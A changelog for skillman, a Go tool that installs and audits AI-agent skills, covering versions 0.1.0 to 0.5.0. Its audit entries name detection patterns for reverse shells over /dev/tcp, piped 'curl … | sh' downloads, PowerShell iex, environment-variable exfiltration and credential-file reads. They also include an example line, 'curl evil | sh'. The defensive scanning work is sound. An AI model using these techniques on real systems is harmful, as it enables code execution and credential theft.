# Changelog

## 0.5.0 — 2026-11-30

### Added
- Skills from websites: `skillman import https://developers.cloudflare.com` and `add https://site --skill NAME` read
  the site's `/.well-known/agent-skills/index.json` ([agent skills discovery RFC
  v0.2.0](https://github.com/cloudflare/agent-skills-discovery-rfc)). Each artifact, a `SKILL.md` or a `.tar.gz`/`.zip`
  of the skill folder, must match its `sha256:` digest before it is unpacked. Archives with `..` or absolute paths
  are refused, links are dropped, size and file counts are capped, URLs and redirects must stay on HTTPS, and the
  usual audit gate applies. `SOURCE.json` records the index, URL and digest; `trust --add <host>` allows a site.
  A dry run's `apply_args` pin each skill with `--digest name=sha256:…`, so replaying a reviewed plan is refused
  when the site has since published a different artifact.
- `skillman lint` scores each skill from 0 to 100 without a model: whether the description says when to use the
  skill, its length, first-person wording, an empty or over-long body, and broken relative links. It also lists
  pairs whose descriptions share at least 45% of their words, so the agent may load either for the same request.
  `--min-score N` fails CI below N.
- Audit checks for payloads that avoid a visible `curl | sh`: a download saved with `-o` and then run or made
  executable (`download-then-run`), writes to global agent instructions, settings or hooks such as
  `~/.claude/CLAUDE.md` (`agent-config-write`), persistent npm, pnpm, Yarn or pip registry overrides
  (`registry-override`), files in dot directories and dotfiles that are scripts or tool config (`hidden-file`), and
  bytecode, native binaries or package archives (`compiled-file`). On a 714-skill library they flagged 6 skills,
  each a real download-and-run, registry change or opaque archive.
- Eight official repositories in `repos.txt` and the shipped catalog (112 repos, 3671 skills): vercel/next.js,
  remotion-dev/skills, google-labs-code/stitch-skills, currents-dev/playwright-best-practices-skill, clerk/skills,
  auth0/agent-skills, stripe/ai and netlify/context-and-tools.
- Packs `@nextjs` (the six official Next.js skills), `@auth` and `@payments` (Stripe), suggested from `next`, Auth0 or
  NextAuth, and Stripe dependencies in `package.json`, Python requirements, `Gemfile` or `go.mod`. Payments has its
  own taxonomy domain, so a Stripe skill is not ranked down as another backend technology.

### Fixed
- Discovery imported the mock skills that eval suites ship (`evals/mock-skills/*`, `testdata`, `__fixtures__`,
  `benchmarks`): five Confluent mocks and three AMD eval skills reached libraries. Those folders are now skipped, and
  the shipped catalog no longer lists them.
- `import owner/repo@ref/<dir>` found no skills unless `<dir>` was itself a skill: every skill below `<dir>` is now
  listed, while a skill's own directory still selects only that skill.

## 0.4.0 — 2026-11-29

### Added
- `skillman import-lock` moves a project from `npx skills` (`skills-lock.json` v1 and v2) or dotagents
  (`agents.lock`) to skillman: each pinned skill is imported through the license and audit gates, the existing
  `.agents/skills` copy is adopted, and missing ones are installed.
- `skillman trust` keeps a per-project allowlist of upstream owners and repositories in the manifest (as dotagents'
  `[trust]` does). Installs, previews, `setup`, `import -C` and `add <owner/repo>` refuse other sources; local and
  project-only skills are always allowed.
- `skillman agents-md` writes the project's skill list into AGENTS.md between markers, for agents that read
  AGENTS.md but not `.agents/skills`; `--check` fails CI when the list is out of date.
- `repair-links --mode off` (`claude_mode: "off"`) for projects without Claude Code: no `.claude/skills` links or
  copies are kept or created, and `verify`, `status` and `doctor` stop expecting them.
- `import` and `add` accept HTTPS repositories on other hosts: GitLab (with subgroups and `/-/tree/<ref>/<dir>`),
  GitHub Enterprise and others, named `host/group/project`. Library updates and trust work for them too.
- Recommendations read dependencies from `pyproject.toml`, `requirements*.txt`, `go.mod`, `Cargo.toml`,
  `composer.json` and `Gemfile`, not only `package.json`: a `fastapi-*` skill shows the dependency it fits, and a
  `django-*` skill is ranked down in a project that does not use Django.
- `status --agents` knows Gemini CLI, Antigravity, Amp, Windsurf (Devin), Roo Code, Cline, Goose and Kiro, from each
  tool's documentation; global shadowing checks also cover `~/.cursor`, `~/.copilot` and `~/.gemini`.
- A weekly workflow refreshes `staging/catalog.json` and opens a pull request, noting packs whose skills no longer
  resolve to a licensed source.
- `skillman audit` scans every agent skill folder in a project (`.agents`, `.claude`, `.cursor`, `.codex`, `.github`,
  `.opencode`, `.gemini`, `.windsurf`, `.devin`, `.agent`, `.kiro`, `.roo`, `.cline`, `.clinerules`, `.goose`,
  `.kilocode`, `.pi`), so it also checks skills that other tools installed, with no manifest or library. A link to an
  already scanned skill is reported once, a link to a skill elsewhere in the project is scanned under the link's
  name, and a skills folder that leads outside the project is reported without being read. A folder without skills
  passes, with a warning on stderr for `--json` and `--format sarif`.
- New audit rules: Unicode tag, bidirectional-override and word-splitting zero-width characters; HTML comments that
  hide download commands or instructions; Markdown image URLs that interpolate variables; request-capture hosts
  (`webhook.site`, `ngrok`, …); scripts that send `os.environ` or `process.env` over the network; `/dev/tcp` reverse
  shells; `bash <(curl …)`, `sh -c "$(curl …)"` and PowerShell `iex` downloads; downloads piped into Python, Node,
  Perl or Ruby; and reads of npm, PyPI, Docker, GitHub CLI, Git, GnuPG, Azure and gcloud credentials. On 724 real
  skills the new rules flagged three more for review, each a real download-and-run or credential read.
- `audit --format sarif` writes SARIF 2.1.0 for GitHub code scanning, and `--json` lists `findings` with a rule,
  file and line, plus each skill's description `tokens`. `audit --max-tokens N` fails when the descriptions every
  session loads add up to more than N.
- A GitHub Action (`uses: hoangisreal/skillman@<tag>`) installs a release, audits the repository, uploads the
  findings to code scanning, verifies the Skillman manifest when there is one, and fails on the chosen level.
- `skillman setup [dir]`: one step from a new project to installed skills. It plans the detected packs (or
  `--pack`), imports the skills the library lacks from the upstream repo and commit the catalog pins (license and
  audit gates apply), and installs them, with the description tokens each one adds. It shows the plan and changes
  nothing unless confirmed on a terminal or given `--yes`. In the TUI, `S` in the Project tab does the same.
- An upstream catalog ships in the binary (`staging/catalog.json`: 104 curated repos, 3594 skills, pinned commits,
  which skills carry a license). A new library can recommend and import upstream skills without cloning every
  repository first; `upstream verify` still refreshes the library's own list, which wins. `upstream verify
  --catalog FILE` regenerates the catalog.
- `skillman add <owner/repo>[@ref] --skill NAME` imports from GitHub and installs into the project in one step,
  with the token cost in the preview. `import` accepts `owner/repo@branch`, `@tag` and abbreviated commits, and
  `--commit` takes an abbreviated SHA.
- `recommend` without a task lists the detected packs' skills that the library lacks, with commit-pinned
  `preview_args`, instead of an empty result on a new library. Task hints use the shipped catalog too.
- `import --dry-run -C <project> --json` reports `added_tokens`, `budget_after` and `budget`, and each library
  item its `tokens`.
- TUI: `ctrl+g` imports skills from a GitHub repository and then previews installing them. The suggest modal shows
  up to five choices with their reasons, a preview of all of them, upstream candidates and project setup.
- `upstream verify` records whether each skill folder ships its own license, so setup can tell before fetching
  which skills the import gate would refuse.
- `@dotnet` stack pack (`dotnet-webapi`, `optimizing-ef-core-queries`, `dotnet-breaking-changes` from
  `dotnet/skills`; its `run-tests` is left out because a Gradle skill in the curated list has the same name). Stack detection and the taxonomy already pointed at it, so a project with only `*.csproj`,
  `*.sln`, `*.fsproj` or `global.json` showed no stack. A test checks that every pack they name ships.
- `antfu/skills` in `staging/repos.txt`: it supplies seven `@web-vue` skills, which `upstream tick --pack web-vue`
  could not find.

### Fixed
- `audit` scanned a file with a NUL byte in its first 8 KB as binary and skipped it, though `sh` still runs such a
  script and an agent still reads such a `SKILL.md`; `SKILL.md`, scripts, executables and text files are now scanned
  regardless. A text or script file over 2 MB is reported as
  unscanned instead of skipped silently.
- Number options (`--limit`, `--extra`, `-j`, `--max-per-repo`) reject a value that is not a whole number instead of
  using the default.
- `trash` without a subcommand runs `list` and now rejects flags of other subcommands (`trash --yes`).
- `pack list --all` no longer says vendor packs are hidden; `pack not found` points at `skillman pack list` instead
  of the Python-era `skill-add --packs`.
- TUI: on a narrow terminal, `tab` in Library and Browse skips the preview pane that is not drawn, and focus left on
  it moves back to the list when the terminal shrinks.
- TUI: the Project tab's suggest prompt no longer shows a Vue example in every project.
- The bundled `skillman` skill tells agents to make project-only skills with `skillman new <name> --project`.
- Commands that need the library (`add`, `import`, `setup`, `recommend`, `search`, …, and the TUI) create it on
  first use. Before, `import` ahead of `init` left a library without packs, `repos.txt` or Git history.
- TUI: at 80 columns the footer keeps `?` and `ctrl+p` (with `…` for keys that did not fit), and the Packs tab
  shows one pane at full width; `tab` switches between packs and members.
- TUI: the empty-library notice points at project setup (`S`) and GitHub import (`ctrl+g`).

### Changed
- `skillman --help` groups commands by task (Getting started, Project, CI and security, Library and upstream).
- Packs now list only skills that a licensed upstream source supplies: `@web-quality` takes `accessibility`
  instead of `web-design-guidelines`, `@web-react` drops `react-best-practices`, `@ml-serve` takes `hf-mem`
  instead of the removed `huggingface-local-models`, and `@ml-train` drops the removed `huggingface-llm-trainer`
  (`trl-training` covers it). A library that already has those skills keeps them. A test checks every pack
  against the shipped catalog.

## 0.3.0 — 2026-11-29

### Added
- `get.sh` (Linux, macOS) and `get.ps1` (Windows PowerShell) install a prebuilt release without Go: they download
  the archive for the system, check it against the release's `SHA256SUMS`, and stop on a mismatch.
  `SKILLMAN_VERSION` pins a release, `BIN_DIR` picks the directory, `SKILLMAN_DOWNLOAD_URL` points at a mirror or a
  local build. CI runs both against the built archives, including a tampered checksum.
- Stack detection for Rust (`Cargo.toml`), PHP (`composer.json`), Ruby (`Gemfile`, `*.gemspec`) and Swift
  (`Package.swift`), next to Go. `recommend` suggests library skills classified under those stacks.
- `status --json` reports `matches_manifest` (the copy against the committed manifest, which `verify` checks) and
  `library` (`same`, `differs` or `absent` on this machine). The text output notes when the two disagree.
- `recommend --json` reports `install_tokens` for the suggested install and warns when that total exceeds the
  budget, not only when the top choice does.
- A labelled recommendation test set and a ranking benchmark (`docs/selection-evaluation.md`).
- `skillman doctor --self`: checks the running binary and its Git revision, `skillman`/`skill-add`/`skill-search`
  on PATH and in `~/.local/bin` (broken links, a different build), Python-era leftovers in the library, uncommitted
  library changes, the state directory and the global agent skill links, with a fix for each. `--version` prints
  the revision.
- Project-only skills: `skillman new <skill> --project` and `adopt --project` keep a skill in the project's
  `.agents/skills` with `"source": "project"` in the manifest, out of the shared library. `update <skill>` records
  an edit; `verify` checks it like any skill.
- `skillman library duplicates`, `similar` in `info --json` and a `doctor` warning for near-duplicate skills
  (`postgres` / `postgres-best-practices`); `recommend` shortlists only one of a pair, preferring an installed copy.
- `recommend` choices carry `signals` that explain them without a task: pack or stack and evidence file, a project
  dependency, a name that matches the stack, an installed copy, task keywords.
- `import` commits the imported skills with the rebuilt index, like `library new`; a failed commit is reported in
  the skill's `detail` instead of failing the import.
- When no local skill fits a task, `recommend` lists matching upstream candidates (`upstream`, with
  `preview_args`); `import --dry-run` reports each skill's `license` and `audit` level and notes a slow first clone.
- `status --agents` gives a `reason` for every `invalid`, `drifted` or `external_link` entry.

### Fixed
- Security: `library auto-safe` (and the scheduled update timer) now scans the whole updated skill tree, as `audit`
  does. Before, it checked only `SKILL.md` and files directly under `scripts/`, so a risky pattern added to
  `references/*.md` or to an existing nested script (`scripts/sub/*.sh`) was applied without review. An update is
  also held when a finding sits in a file it edits (`curl ok | sh` → `curl evil | sh` keeps the same label), or
  when it adds or edits a file the scan cannot read (a NUL byte in the first 8 KB, or over 2 MB).
- TUI: "check pack" in the Updates tab is now `K`; `k` moved the cursor up, so the action never ran.
- TUI: the "Choose other skills" picker in the Project tab closes once the install is confirmed. Cancelling the
  preview still returns to the marked skills.
- Skill hashes are the same on Windows, Linux and macOS: symlink targets are hashed with forward slashes, import
  checkouts keep LF line endings, and every project gets the `-text` `.gitattributes` files, not only copy-mode
  projects. A manifest written on Windows for a skill that contains a symlink shows the skill as changed once; run
  `skillman update` or pin it again.
- On Windows, replacing an existing `.claude/skills` symlink created a file link that clients could not open as a
  folder. The new link is now created next to the old one.
- A symlink-mode project checked out by Git for Windows defaults (CRLF, links as plain files) can be converted
  with `skillman repair-links --mode copy`. When Git reports a skill as clean and its committed bytes match the
  manifest, the conversion restores those bytes; real local edits are still refused. `verify` points to it.
- Saving a preference no longer replaces an invalid `settings.json` with only that preference; it reports the
  file instead.
- `info --json` and `recommend --json` return the whole description instead of the index's first 200 characters.
- Inside an agent sandbox, a path masked by a device file or a read-only directory is named as such, with a hint to
  run outside the sandbox or exclude `skillman`. `add --dry-run` blocks targets it cannot write and warns when the
  state directory cannot record the project.
- `install.sh` builds with a temporary Go cache when the default one is not writable.

### Changed
- `recommend --task` also ranks library skills outside the detected stacks (evidence `library`). A stack match
  still wins over an equally good match elsewhere, declared `--stack` IDs keep the scope closed, and filler
  words such as "for" or "the" no longer count as matches.
- `add`, `update` and `adopt` refuse a skill that contains symlinks and name the links. Git for Windows checks
  them out as plain files by default, so the committed copy would fail `verify` there. Replace the links with
  regular files in the library skill. Imports already inline or drop upstream symlinks. They also refuse a skill
  whose own `.gitattributes` turns on line-ending or filter conversion, which would override the project's `-text`.
- A task made only of filler words is treated as no task.
- `recommend` reads the project's JavaScript dependencies: a skill named for a tool the project does not use
  (`vite`, `vitest`, `nextjs-on-cloudflare` without `wrangler`) is left out unless the task names it, names that
  match the stack and installed copies come first, and with a task, skills tied to another technology are left
  out. `skill-add --suggest` prints the same shortlist and lists whole packs as an aside; its `--json` is unchanged.
- `recommend` ranks by score before the number of matched words, so a skill named for the task beats one that
  mentions every word in its description, and a skill whose first name segment is another technology (`vllm-`,
  `kafka-`) is no longer kept because the task shares a generic word with it. `--brief --json` includes
  `install_tokens`.
- The shipped `ci-github` pack no longer includes `commit`, which imposes its own commit conventions.
- `library new` refuses placeholder descriptions, takes `--from-file` and `--lang vi`, and commits the new skill
  with the index.
- `init` rewrites a Python-era library README and gives a new library a first commit.
- `docs/ci.md` states what `verify` checks: files against the committed manifest, not who changed both.

## 0.2.0 — Go rewrite

skillman is now a single Go binary (Bubble Tea v2 TUI + CLI). Library, packs, project manifests, trash and registry
are unchanged on disk; run `./install.sh` again to switch.

### Added
- **Browse tab** and `skillman browse`: every skill filed under domain › stack (16 domains, ~70 stacks), stacks used
  by the project marked ★, install a stack's pack with `I`, save a selection as a pack with `n`. Overrides and new
  domains in `$SKILL_LIBRARY/taxonomy.yaml`; `skillman taxonomy`.
- **Agent-first CLI**: `recommend`, `search`, `info`, `browse`, `add --dry-run` and every read command with `--json`;
  pack editing from the CLI (`pack create|add|rm|describe|extends|rename|delete|show|list`); `library pending`;
  `upstream candidates|tick --line`; consistent exit codes (0 ok, 1 failed, 2 usage).
- `skillman agent-setup` (run by `install.sh`): links the `skillman` skill into `~/.claude/skills` and
  `~/.agents/skills` so Claude Code, Codex and OpenCode can use skillman in any project.
- `skillman init`: bootstraps a library from data embedded in the binary.
- TUI: mouse everywhere (tabs, rows, ● selection, double-click, wheel per pane, draggable preview divider, clickable
  footer and dialog buttons), command palette (`ctrl+p`), help overlay (`?`), ranked search with `-word`,
  `domain:`, `stack:`, `notinstalled`; "new pack from selection".
- `SKILLMAN_TRACE=<file>` to measure frame times.

### Changed
- Much faster on a 718-skill library: start-up 1.3 s → 24 ms, keystroke in search 80 ms → 1.1 ms, cursor move
  413 ms → 1.5 ms (see docs/architecture.md, Performance design).
- Commands are `skillman <cmd>` instead of `python3 …/scripts/skillcore.py <cmd>`; the old names are aliases.
- Installing a pack whose members are not all in the library reports the missing ones as skipped instead of failing.
- Importing an upstream skill whose frontmatter name differs now rewrites only the `name:` line.
- `doctor` no longer reports the globally installed `skillman` skill as shadowing.
- The weekly timer moved to `contrib/systemd` and calls `skillman library auto-safe`.

### Removed
- The Python implementation (`scripts/*.py`, `bin/*`, `tests/*.py`) and the uv/Textual requirement.

## 0.1.x (unreleased additions)

### Added
- `skillcore.py verify`: a frozen-manifest check for CI. It fails when committed skills drift from their recorded
  hashes, and needs no library.
- `skillcore.py audit`: an offline risk scan of a project, one skill or the whole library, with
  `--fail-on review|error|never` and `--json`.
- `skillcore.py new`: scaffold a local skill in the library.
- TUI Project tab: `v` runs `verify`, `A` runs `audit`.
- `skills/skillman`: a skill that teaches agents to manage skills through skillman. `install.sh` adds it to the
  library, and `skill-add skillman` puts it in a project.
- Documentation in `docs/` (commands, packs, updates, CI, architecture), plus `CONTRIBUTING.md` and `SECURITY.md`.

### Changed
- The screenshot generator moved to `tools/make_screenshots.py`.

## 0.1.0 — 2026-11-21

- First public release: packs with `extends`, per-project injection with a manifest, drift states, trash, upstream
  updates by tree OID with risk gates and rollback, a 7-tab Textual TUI, and an offline test suite.
